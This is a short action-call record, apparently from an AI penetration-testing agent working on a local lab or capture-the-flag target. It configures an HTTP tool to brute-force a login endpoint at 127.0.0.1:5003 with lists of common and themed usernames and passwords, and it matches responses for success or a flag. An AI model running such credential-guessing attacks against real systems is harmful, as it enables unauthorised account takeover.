# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用常见用户名密码组合批量尝试登录","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":\"{{params(u)}}\",\"password\":\"{{params(p)}}\"}","content-type":"application/json","fuzztag":true,"max-requests":30,"method":"POST","regexp-match":"Login successful|userID|flag","url":"http://127.0.0.1:5003/login","variables":{"p":["admin","password","123456","admin123","medguard","doctor","nurse","prescription","letmein","12345678"],"u":["admin","doctor","nurse","user","test","medguard"]}},"identifier":"login_bruteforce_common"}
```

